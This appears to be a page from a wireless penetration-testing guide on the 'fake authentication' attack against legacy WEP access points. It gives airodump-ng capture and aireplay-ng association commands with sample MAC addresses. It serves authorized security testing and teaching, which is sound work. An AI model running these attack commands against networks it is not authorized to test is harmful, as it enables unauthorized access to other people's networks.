---
description: Associate a test adapter with an authorized WEP access point.
icon: user-secret
---

# Fake Authentication Attack

Fake authentication is useful when an authorized WEP network has no connected clients. It can make a test adapter appear associated with the access point.

{% hint style="warning" %}
This technique applies to legacy WEP networks. It does not authenticate a client to WPA or WPA2 PSK networks.
{% endhint %}

### Capture the target network

Start a capture on the authorized network channel:

{% code overflow="wrap" %}
```bash
airodump-ng --channel 11 -w CAPTURE --essid WIFI wlan0mon
```
{% endcode %}

### Authenticate the test adapter

Use `-h` to specify the MAC address of the test adapter. The following command sends authentication frames continuously.

{% code overflow="wrap" %}
```bash
aireplay-ng -1 0 -e WIFI -a 70:4F:57:CA:D9:73 -h 00:C0:CA:BD:08:90 wlan0mon
```
{% endcode %}

The access point can now treat the specified adapter as an associated client.

<figure><img src="../../.gitbook/assets/image (36).png" alt=""><figcaption></figcaption></figure>
